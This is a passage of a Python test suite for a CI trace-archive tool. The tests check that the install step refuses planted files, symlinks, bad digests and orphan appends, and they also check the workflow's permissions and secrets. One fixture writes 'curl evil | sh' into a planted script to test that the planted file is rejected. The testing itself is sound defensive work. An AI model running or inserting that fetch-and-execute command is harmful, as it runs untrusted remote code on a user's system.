    def test_a_pull_request_of_another_repository_is_not_trusted(self):
        pr = dict(merged(2800), url="https://github.com/evil/repo/pull/2800")
        gh, _ = self.collected(805, 2800, {2800: pr})
        self.assertEqual(self.decide(gh), [])


# ---------------------------------------------------------------- decisions on the traces committed by hand (gap O5)
def committed_trace(path: str, rid: int, pr: int, stated_rid: int = None) -> str:
    """A trace as a person commits it under docs/factory/traces/: the run's workflow_run_id in its attrs (as every
    live job writes it), pr.opened naming the pull request. Returns the trace id."""
    tid = tr.trace_id(REPO, rid)
    root = tr.attempt_span_id(tid, 1)
    em = tr.Emitter(path, "propose", tid, RUN_TYPE, {"kind": "job", "id": "propose"}, env={})
    span = "spn_" + "b2" * 8
    em.emit("job.started", "started", span_id=span, parent_span_id=root,
            attrs={"job": "propose", "workflow_run_id": str(stated_rid or rid)})
    em.emit("pr.opened", "ok", span_id=span, parent_span_id=root, actor={"kind": "bot", "id": "github-actions"},
            attrs={"url": f"https://github.com/{REPO}/pull/{pr}"})
    em.emit("job.ended", "ok", span_id=span, parent_span_id=root)
    return tid


class CommittedTraces(Base):
    """A trace a person committed (docs/factory/traces/NNNN-*.jsonl) is skipped by collect, so its run's decision
    used to be lost. decisions(traces_dir=...) archives it as a run's: <month>/<tid>/trace.jsonl, the committed
    bytes unchanged, beside the append.jsonl."""

    def setUp(self):
        super().setUp()
        self.cfile = os.path.join(self.hand, "0009-issue-5.jsonl")
        self.tid = committed_trace(self.cfile, 4242, 2464)
        with open(self.cfile, "rb") as f:
            self.cbytes = f.read()
        self.gh = StandIn(prs={2464: merged(2464)})

    def decide(self, out):
        return archive.decisions(out, REPO, self.gh, archive_dir=self.arch, env={}, say=lambda *_: None,
                                 traces_dir=self.hand)

    def test_a_committed_traces_merge_is_appended_once_beside_its_byte_copy(self):
        got = self.decide(self.out)
        self.assertEqual([(d["trace_id"], d["event"], d["actor"], d["committed_trace"]) for d in got],
                         [(self.tid, "human.merged", "person:homepods", "0009-issue-5.jsonl")])
        base = os.path.join(self.out, "2026-12", self.tid)
        self.assertEqual(sorted(os.listdir(base)), ["append.jsonl", "trace.jsonl"])
        with open(os.path.join(base, "trace.jsonl"), "rb") as f:
            self.assertEqual(f.read(), self.cbytes)                           # the committed bytes, unchanged
        with open(self.cfile, "rb") as f:
            self.assertEqual(f.read(), self.cbytes)                           # the committed file never edited
        ap = tr.read_lines(os.path.join(base, "append.jsonl"))
        self.assertEqual(len(ap), 1)
        ev = json.loads(ap[0])
        self.assertEqual((ev["op"]["name"], ev["producer"], ev["trace"]["trace_id"]),
                         ("human.merged", "archive", self.tid))
        self.assertEqual(tr.validate(tr.read_lines(self.cfile) + ap), [])
        # the month is the run's creation, read from GitHub for the run id the trace states
        self.assertIn(["gh", "api", f"repos/{REPO}/actions/runs/4242", "-q", archive.RUN_JQ], self.gh.calls)
        # once: again in the same collection, and after install from a later week
        self.assertEqual(self.decide(self.out), [])
        self.assertEqual(archive.check(self.out), [])
        self.assertEqual(archive.install(self.out, self.arch, "2026-12-15")[0], 0)
        self.assertEqual(archive.verify(self.arch), ([], {"traces": 1, "events": 3, "files": 0, "appends": 1,
                                                          "index_lines": 1, "declared_invalid": 0}))
        out2 = os.path.join(self.t, "out2")
        self.assertEqual(self.decide(out2), [])
        self.assertEqual(archive.payload(out2), [])
        # collect still skips the run (now already archived)
        self.assertIn(self.tid, archive.archived_ids(self.arch))
        # a checkpoint covers the trace with its decision, as any archived run's
        doc = checkpoint.build_doc("2026-12", self.arch, None)
        entry = next(t for t in doc["traces"] if t["trace_id"] == self.tid)
        self.assertEqual(entry["head"], tr.head_digest(tr.read_lines(self.cfile)))
        self.assertTrue(entry["append_sha256"])

    def test_open_waits_and_a_reconstructed_decision_is_not_appended(self):
        self.gh.prs[2464] = dict(merged(2464), state="OPEN")
        self.assertEqual(self.decide(self.out), [])
        self.assertFalse(os.path.exists(os.path.join(self.out, "2026-12")))  # no copy without a decision
        # 0001 holds its (reconstructed) merge already: nothing is appended to it, and no gh call is made for it
        shutil.copy(os.path.join(ROOT, "docs", "factory", "traces", "0001-issue-2361.jsonl"), self.hand)
        os.unlink(self.cfile)
        gh = StandIn()
        self.assertEqual(archive.decisions(self.out, REPO, gh, archive_dir=self.arch, env={}, say=lambda *_: None,
                                           traces_dir=self.hand), [])
        self.assertEqual(gh.calls, [])

    def test_a_trace_whose_run_id_does_not_derive_its_id_is_not_decided(self):
        os.unlink(self.cfile)
        tid = committed_trace(os.path.join(self.hand, "0010-x.jsonl"), 5151, 2464, stated_rid=5152)
        said = []
        got = archive.decisions(self.out, REPO, self.gh, archive_dir=self.arch, env={}, say=said.append,
                                traces_dir=self.hand)
        self.assertEqual(got, [])
        self.assertTrue(any(tid in s and "no workflow_run_id in the committed trace derives its trace id" in s
                            for s in said), said)
        self.assertEqual(archive.payload(self.out), [])

    def test_install_and_verify_refuse_a_copy_that_differs_and_an_orphan_append(self):
        self.decide(self.out)
        tpath = os.path.join(self.out, "2026-12", self.tid, "trace.jsonl")
        with open(tpath, "ab") as f:
            f.write(b"\n")                                                     # one byte more than committed
        code, msg = archive.install(self.out, self.arch, "2026-12-15")
        self.assertEqual(code, 1)
        self.assertIn("not byte-identical to the committed trace 0009-issue-5.jsonl", msg)
        self.assertEqual(os.listdir(self.arch), [])
        with open(tpath, "wb") as f:
            f.write(self.cbytes)
        self.assertEqual(archive.install(self.out, self.arch, "2026-12-15")[0], 0)
        installed = os.path.join(self.arch, "2026-12", self.tid, "trace.jsonl")
        with open(installed, "ab") as f:
            f.write(b"\n")
        self.assertTrue(any("not byte-identical" in p for p in archive.verify(self.arch)[0]))
        with open(installed, "wb") as f:
            f.write(self.cbytes)
        # an append with no trace.jsonl beside it is still refused, even for a committed trace's id
        os.unlink(installed)
        self.assertTrue(any("no trace.jsonl beside it" in p for p in archive.verify(self.arch)[0]))
        orphan = os.path.join(self.t, "orphan")
        os.makedirs(os.path.join(orphan, "2026-12", self.tid))
        shutil.copy(os.path.join(self.arch, "2026-12", self.tid, "append.jsonl"),
                    os.path.join(orphan, "2026-12", self.tid, "append.jsonl"))
        shutil.rmtree(os.path.join(self.arch, "2026-12"))
        code, msg = archive.install(orphan, self.arch, "2026-12-16")
        self.assertEqual(code, 1)
        self.assertIn("no trace.jsonl beside it", msg)

    def test_lineage_and_liveness_see_the_merge_as_observed(self):
        import liveness  # noqa: PLC0415
        self.decide(self.out)
        self.assertEqual(archive.install(self.out, self.arch, "2026-12-15")[0], 0)
        res = tr.lineage(pr=2464, archive_dir=self.arch, traces_dir=self.hand)
        link = {ln["link"]: ln for ln in res["links"]}
        self.assertEqual(link["merge"]["label"], "observed")
        self.assertIn("person:homepods", link["merge"]["detail"])
        self.assertIn("archive", link["merge"]["detail"])
        self.assertEqual(link["run"]["traces"], [self.tid])
        # the committed file and its archived copy join by event id: the trace is read once
        self.assertEqual(len(tr.load_traces(self.arch, self.hand)[self.tid]), 4)
        (o5,), rec = liveness.check(self.arch, self.hand, gaps=("O5",))
        self.assertFalse(rec.problems, rec.problems)
        self.assertEqual(o5["status"], liveness.SEEN, o5)
        self.assertIn("PR #2464 by person:homepods", " ".join(o5["evidence"]))


# ---------------------------------------------------------------- check and install (the propose job's trusted copy)
class Install(Base):
    def good(self):
        d = self.art(901, b"f\n", pr=None)
        self.collect(StandIn({"factory.yml": [901]}, {901: d}))
        return tr.trace_id(REPO, 901)

    def test_a_planted_file_outside_the_layout_is_rejected(self):
        tid = self.good()
        self.assertEqual(archive.check(self.out), [])
        for rel in ("evil.sh", "2026-12/run.py", f"2026-12/{tid}/files/notes.md", "index/2026-12-15.jsonl",
                    "2026-12/index-2026-12-15.jsonl", ".github/workflows/x.yml"):
            p = os.path.join(self.out, *rel.split("/"))
            os.makedirs(os.path.dirname(p), exist_ok=True)
            with open(p, "w") as f:
                f.write("x")
            probs = archive.check(self.out)
            self.assertTrue(any(rel in x for x in probs), (rel, probs))
            os.unlink(p)
        self.assertEqual(archive.check(self.out), [])

    def test_a_link_a_bad_digest_and_a_cap_are_rejected(self):
        tid = self.good()
        fdir = os.path.join(self.out, "2026-12", tid, "files")
        name = "1" * 64
        os.symlink("/etc/hostname", os.path.join(fdir, name))
        self.assertTrue(any("a link" in x for x in archive.check(self.out)))
        os.unlink(os.path.join(fdir, name))
        with open(os.path.join(fdir, name), "wb") as f:
            f.write(b"not those bytes")
        self.assertTrue(any("do not match" in x for x in archive.check(self.out)))
        os.unlink(os.path.join(fdir, name))
        os.symlink(self.t, os.path.join(self.out, "2026-11"))
        self.assertTrue(any("2026-11: a link" in x for x in archive.check(self.out)))
        os.unlink(os.path.join(self.out, "2026-11"))
        orig = archive.FILES_TOTAL
        archive.FILES_TOTAL = 1
        try:
            self.assertTrue(any("total cap" in x for x in archive.check(self.out)))
        finally:
            archive.FILES_TOTAL = orig

    def test_install_adds_new_files_only_under_the_archive(self):
        tid = self.good()
        code, msg = archive.install(self.out, self.arch, "2026-12-15")
        self.assertEqual(code, 0, msg)
        self.assertTrue(os.path.isfile(os.path.join(self.arch, "2026-12", tid, "trace.jsonl")))
        self.assertTrue(os.path.isfile(os.path.join(self.arch, "2026-12", "index-2026-12-15.jsonl")))
        code, msg = archive.install(self.out, self.arch, "2026-12-15")      # again: refuses to overwrite
        self.assertEqual(code, 1)
        self.assertIn("already exists", msg)
        self.assertFalse(os.path.exists(os.path.join(self.arch, "2026-12", "index-2026-12-15-2.jsonl")))   # nothing written
        self.assertEqual(archive.install(self.out, os.path.join(self.t, "elsewhere"), "2026-12-15")[0], 1)
        self.assertEqual(archive.install(self.out, self.arch, "15-12-2026")[0], 1)

    def test_a_second_collection_of_the_same_day_gets_its_own_index(self):
        # 2026-12-28: the weekly run was refused because an archive made by hand had the same last day
        self.good()
        month = os.path.join(self.arch, "2026-12")
        os.makedirs(month)
        for n in ("", "-2"):
            with open(os.path.join(month, f"index-2026-12-15{n}.jsonl"), "w") as f:
                f.write("{}\n")
        code, msg = archive.install(self.out, self.arch, "2026-12-15")
        self.assertEqual(code, 0, msg)
        with open(os.path.join(month, "index-2026-12-15-2.jsonl")) as f:
            self.assertEqual(f.read(), "{}\n")                              # untouched
        self.assertTrue(os.path.isfile(os.path.join(month, "index-2026-12-15-3.jsonl")))
        self.assertEqual([p for p in archive.verify(self.arch)[0] if "index-" in p], [])
        import liveness
        import metrics
        third = os.path.join(month, "index-2026-12-15-3.jsonl")
        self.assertEqual(liveness.INDEX_RX.match("index-2026-12-15-3.jsonl")[1], "2026-12-15")
        self.assertTrue(metrics._not_a_trace(third))
        for n in range(3, 10):
            open(os.path.join(month, f"index-2026-12-15-{n}.jsonl"), "a").close()
        self.assertEqual(archive.index_name("2026-12-15", self.arch), "2026-12/index-2026-12-15.jsonl")   # then refused

    def test_install_refuses_a_planted_file_and_writes_nothing(self):
        self.good()
        with open(os.path.join(self.out, "planted.sh"), "w") as f:
            f.write("curl evil | sh\n")
        code, msg = archive.install(self.out, self.arch, "2026-12-15")
        self.assertEqual(code, 1)
        self.assertIn("planted.sh", msg)
        self.assertEqual(os.listdir(self.arch), [])

    def test_nothing_new_is_exit_3_and_no_pull_request(self):
        res = self.collect(StandIn({"factory.yml": [902]}, {}))   # a run without a trace: index only
        self.assertEqual(self.run_line(res, 902)["status"], "no_trace")
        self.assertEqual(archive.install(self.out, self.arch, "2026-12-15")[0], 3)
        self.assertEqual(os.listdir(self.arch), [])

    def test_pr_body_states_the_index_and_defuses_markup(self):
        self.good()
        archive._write_index(self.out, [{"entry": "listing", "problem": "x | <b>@someone</b>"}])
        body = archive.pr_body(self.out, "2026-12-15")
        self.assertIn("| Run | Workflow | Trace | Status |", body)
        self.assertIn("Not auto-merged", body)
        self.assertNotIn("<b>", body)
        self.assertNotIn("@someone", body)


    def test_an_append_without_its_trace_is_not_installed(self):
        os.makedirs(os.path.join(self.out, "2026-12", "trc_" + "0" * 32))
        with open(os.path.join(self.out, "2026-12", "trc_" + "0" * 32, "append.jsonl"), "w") as f:
            f.write("{}\n")
        code, msg = archive.install(self.out, self.arch, "2026-12-15")
        self.assertEqual(code, 1)
        self.assertIn("no trace.jsonl beside it", msg)
        self.assertEqual(os.listdir(self.arch), [])


# ---------------------------------------------------------------- checkpoint.py signs what the archive writes
class Checkpoint(Base):
    """An archive written by collect + decisions + install is one tools/factory/checkpoint.py builds and verifies
    (ADR 0085 A1.2): trace directories hold only trace.jsonl, files/ and append.jsonl; the week's index is a file of
    the month directory; a month with a checkpoint is never changed afterwards."""

    def week(self, out, gh, date):
        archive.collect("2026-12-14", date, out, REPO, gh, archive_dir=self.arch, traces_dir=self.hand, env={},
                        say=lambda *_: None)
        archive.decisions(out, REPO, gh, archive_dir=self.arch, env={}, say=lambda *_: None)
        self.assertEqual(archive.check(out), [])
        return archive.install(out, self.arch, date)

    def build(self, month="2026-12"):
        return checkpoint.build_doc(month, self.arch, None)

    def test_a_checkpoint_builds_over_two_weeks_of_archive_and_a_late_decision(self):
        d1 = self.art(1001, b"prompt\n", b"patch\n", pr=3001)
        d2 = self.art(1002)
        prs = {3001: dict(merged(3001), state="OPEN")}
        gh = StandIn({"factory.yml": [1001], "autoheal.yml": [1002]}, {1001: d1, 1002: d2}, prs)
        self.assertEqual(self.week(self.out, gh, "2026-12-15")[0], 0)
        t1, t2 = tr.trace_id(REPO, 1001), tr.trace_id(REPO, 1002)
        doc = self.build()
        self.assertEqual([t["trace_id"] for t in doc["traces"]], sorted([t1, t2]))
        e1 = next(t for t in doc["traces"] if t["trace_id"] == t1)
        self.assertEqual(sorted(e1["files"]), sorted(hashlib.sha256(b).hexdigest() for b in (b"prompt\n", b"patch\n")))
        self.assertIsNone(e1["append_sha256"])                  # the pull request is still open
        self.assertEqual(sorted(doc["month_files"]), ["index-2026-12-15.jsonl"])
        with open(os.path.join(d1, "trace.jsonl"), "rb") as f:
            self.assertEqual(e1["trace_sha256"], "sha256:" + hashlib.sha256(f.read()).hexdigest())
        # the next week: nothing new to collect, but the pull request was merged: one append beside the trace
        prs[3001] = merged(3001)
        out2 = os.path.join(self.t, "out2")
        self.assertEqual(self.week(out2, gh, "2026-12-21")[0], 0)
        doc2 = self.build()
        e1 = next(t for t in doc2["traces"] if t["trace_id"] == t1)
        ap = os.path.join(self.arch, "2026-12", t1, "append.jsonl")
        self.assertEqual(e1["append_sha256"], checkpoint.sha256_file(ap))
        self.assertEqual(sorted(doc2["month_files"]), ["index-2026-12-15.jsonl", "index-2026-12-21.jsonl"])
        # and the command itself, as the operator runs it
        cp = os.path.join(self.t, "2026-12.json")
        pub = os.path.join(self.t, "pubkeys", "incoming")       # public-key-shaped bytes, no signer needed
        os.makedirs(pub)
        for name in checkpoint.PUBKEYS:
            with open(os.path.join(pub, name), "wb") as f:
                f.write(hashlib.sha256(name.encode()).digest())
        kid = checkpoint.key_id_of(pub)
        os.rename(pub, os.path.join(self.t, "pubkeys", kid))
        with contextlib.redirect_stdout(io.StringIO()):
            rc = checkpoint.main(["build", "--month", "2026-12", "--archive", self.arch, "--prev", "none",
                                  "--key-id", kid, "--pubdir", os.path.join(self.t, "pubkeys"), "--out", cp])
        self.assertEqual(rc, 0)
        with open(cp, "rb") as f:
            self.assertEqual(f.read(), checkpoint.encode(checkpoint.build_doc("2026-12", self.arch, None, kid)))
        # the key directory and its revocation list beside the checkpoints are not months
        os.makedirs(os.path.join(self.cps, "keys", kid))
        with open(os.path.join(self.cps, "keys", "revoked.json"), "w") as f:
            f.write('{"revoked": []}')
        self.assertEqual(archive.checkpointed_months(self.cps), set())

    def test_a_checkpointed_month_is_never_changed(self):
        d1 = self.art(1101, b"x\n", pr=3101)
        prs = {3101: dict(merged(3101), state="OPEN")}
        gh = StandIn({"factory.yml": [1101]}, {1101: d1}, prs)
        self.assertEqual(self.week(self.out, gh, "2026-12-15")[0], 0)
        os.makedirs(self.cps)
        with open(os.path.join(self.cps, "2026-12.json"), "wb") as f:
            f.write(checkpoint.encode(self.build()))
        before = checkpoint.encode(self.build())
        # a late decision on a checkpointed month: not appended, and said so in the index
        prs[3101] = merged(3101)
        out2 = os.path.join(self.t, "out2")
        archive.collect("2026-12-14", "2026-12-21", out2, REPO, gh, archive_dir=self.arch, traces_dir=self.hand,
                        env={}, say=lambda *_: None)
        self.assertEqual(archive.decisions(out2, REPO, gh, archive_dir=self.arch, env={}, say=lambda *_: None), [])
        held = [d for d in archive.read_index(out2) if d["entry"] == "decision_not_written"]
        self.assertEqual([(d["trace_id"], d["pr"]) for d in held], [(tr.trace_id(REPO, 1101), 3101)])
        self.assertIn("Decisions not appended", archive.pr_body(out2, "2026-12-21"))
        self.assertEqual(archive.install(out2, self.arch, "2026-12-21")[0], 3)
        # a run of that month collected late is listed, not archived
        d2 = self.art(1102)
        out3 = os.path.join(self.t, "out3")
        res = archive.collect("2026-12-14", "2026-12-21", out3, REPO, StandIn({"factory.yml": [1102]}, {1102: d2}),
                              archive_dir=self.arch, traces_dir=self.hand, env={}, say=lambda *_: None)
        line = self.run_line(res, 1102)
        self.assertEqual(line["status"], "not_archived")
        self.assertIn("already has a checkpoint", line["problems"][0])
        # and install refuses to write into it, whatever the collection holds
        out4 = os.path.join(self.t, "out4")
        os.makedirs(out4)
        shutil.copytree(os.path.join(self.t, "art", "1102"), os.path.join(out4, "2026-12", tr.trace_id(REPO, 1102)))
        shutil.rmtree(os.path.join(out4, "2026-12", tr.trace_id(REPO, 1102), "files"))
        code, msg = archive.install(out4, self.arch, "2027-01-04")
        self.assertEqual(code, 1)
        self.assertIn("already has a checkpoint", msg)
        self.assertEqual(checkpoint.encode(self.build()), before)


# ---------------------------------------------------------------- metrics reads the archive as traces only
class MetricsReadsTheArchive(Base):
    def test_append_and_index_files_are_not_runs(self):
        tid = Install.good(self)
        archive.install(self.out, self.arch, "2026-12-15")
        with open(os.path.join(self.arch, "2026-12", tid, "append.jsonl"), "w") as f:
            f.write("{}\n")
        self.assertTrue(os.path.isfile(os.path.join(self.arch, "2026-12", "index-2026-12-15.jsonl")))
        files = metrics.trace_files([self.hand])
        self.assertEqual([os.path.relpath(f, self.arch) for f in files], [f"2026-12/{tid}/trace.jsonl"])
        runs, bad = metrics.load([self.hand])
        self.assertEqual((list(runs), bad), ([tid], []))


# ---------------------------------------------------------------- the workflow
class Workflow(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        import yaml  # noqa: PLC0415 — the CI tooling suite already depends on PyYAML (g0_wiring)
        with open(WF, encoding="utf-8") as f:
            cls.text = f.read()
        cls.doc = yaml.safe_load(cls.text)
        cls.jobs = cls.doc["jobs"]

    def test_permissions_and_secrets_per_job(self):
        self.assertEqual(self.doc["permissions"], {"contents": "read"})
        self.assertEqual({j: v["permissions"] for j, v in self.jobs.items()},
                         {"collect": {"contents": "read", "actions": "read", "pull-requests": "read"},
                          "propose": {"contents": "write", "pull-requests": "write"}})
        secrets = {j: sorted(set(re.findall(r"secrets\.(\w+)", json.dumps(v)))) for j, v in self.jobs.items()}
        # collect: the operator's confidential-topics list only (ADR 0088 A1.1; no token, no model key). It runs
        # trusted code over downloaded data and executes nothing from it; its permissions stay read-only
        self.assertEqual(secrets, {"collect": ["FACTORY_DENYLIST"], "propose": ["AUTOFIX_TOKEN"]})
        for st in self.jobs["propose"]["steps"]:
            for v in list((st.get("env") or {}).values()) + list((st.get("with") or {}).values()):
                if "AUTOFIX_TOKEN" in str(v):
                    self.assertEqual(v, "${{ secrets.AUTOFIX_TOKEN || github.token }}")

    def test_schedule_dispatch_concurrency_and_main_only(self):
        on = self.doc.get("on") or self.doc.get(True)
        self.assertEqual(on["schedule"], [{"cron": "41 5 * * 1"}])
        self.assertEqual(sorted(on["workflow_dispatch"]["inputs"]), ["since", "until"])
        self.assertEqual(self.doc["concurrency"], {"group": "factory-archive", "cancel-in-progress": False})
        for j in self.jobs.values():
            self.assertIn("github.ref == 'refs/heads/main'", j["if"])
        self.assertIn("needs.collect.outputs.new == 'true'", self.jobs["propose"]["if"])

    def test_pinned_actions_no_expression_in_run_and_no_credential_in_collect(self):
        for j in self.jobs.values():
            for st in j["steps"]:
                if "uses" in st:
                    self.assertRegex(st["uses"], r"^actions/[a-z-]+@[0-9a-f]{40}$")
                self.assertNotIn("${{", str(st.get("run", "")))
        co = self.jobs["collect"]["steps"][0]
        self.assertTrue(co["uses"].startswith("actions/checkout@"))
        self.assertIs(co["with"]["persist-credentials"], False)

    def test_propose_uses_the_trusted_copy_and_opens_one_ready_pr(self):
        run = [st for st in self.jobs["propose"]["steps"] if "run" in st]
        self.assertEqual(len(run), 1)
        s = run[0]["run"]
        self.assertIn('cp tools/factory/archive.py tools/factory/metrics.py tools/factory/trace.py "$T/"', s)
        self.assertIn('"$T/archive.py" check --dir "$A"', s)
        self.assertIn('"$T/archive.py" install --from "$A" --to docs/factory/traces/archive', s)
        self.assertLess(s.index('"$T/archive.py" check'), s.index("git push") if "git push" in s else s.index("push"))
        self.assertEqual(s.count("gh pr create"), 1)
        for never in ("--draft", "gh pr merge", "--auto", "--admin", "--force"):
            self.assertNotIn(never, s)
        self.assertIn('BR="factory/archive-$DATE"', s)
        self.assertIn("user.name=homepods -c user.email=3350272+homepods@users.noreply.github.com", s)
        self.assertIn("nothing new to archive", s)

    def test_the_run_blocks_pass_bash_syntax(self):
        for j in self.jobs.values():
            for st in j["steps"]:
                if "run" in st:
                    p = subprocess.run(["bash", "-n"], input=st["run"], text=True, capture_output=True)
                    self.assertEqual(p.returncode, 0, p.stderr)

    def test_the_deny_list_reaches_collect_only_and_is_never_uploaded(self):
        # ADR 0088 A1.1: the operator's confidential-topics list, a secret. One reference, in the collect step's env;
        # written outside the workspace and outside the directory that is uploaded; exported only when it is set.
        self.assertEqual(self.text.count("secrets.FACTORY_DENYLIST"), 1)
        self.assertIn("          DENYLIST: ${{ secrets.FACTORY_DENYLIST }}", self.text)
        line = [ln for ln in self.text.splitlines() if "FACTORY_DENYLIST_FILE" in ln and "export" in ln]
        self.assertEqual(len(line), 1)
        self.assertIn('if [ -n "${DENYLIST:-}" ]; then (umask 077; printf \'%s\\n\' "$DENYLIST" > "$RUNNER_TEMP/deny.txt"); '
                      'export FACTORY_DENYLIST_FILE="$RUNNER_TEMP/deny.txt"; fi', line[0])
        self.assertLess(self.text.index(line[0]), self.text.index("archive.py collect --since"))
        self.assertIn('path: "${{ runner.temp }}/archive"', self.text)      # what is uploaded: not deny.txt's directory
        self.assertNotIn("deny.txt", self.text.split("archive.py collect --since", 1)[1])
        self.assertNotIn("DENYLIST", self.text.split("\n  propose:", 1)[1])   # the job that pushes never holds it
        self.assertEqual(archive.DENYLIST_ENV, "FACTORY_DENYLIST_FILE")

    def test_g0_wiring_accepts_it(self):
        sys.path.insert(0, os.path.join(ROOT, "tools", "ci"))
        try:
            import g0_wiring  # noqa: PLC0415
        finally:
            sys.path.pop(0)
        self.assertEqual(g0_wiring.check_workflow("factory-archive.yml", self.text), [])
        key = [k for k in g0_wiring.REQUIRED_WIRING if "trace archive" in k]
        self.assertEqual(len(key), 1)
        self.assertRegex(self.text, g0_wiring.REQUIRED_WIRING[key[0]])


if __name__ == "__main__":
    unittest.main()
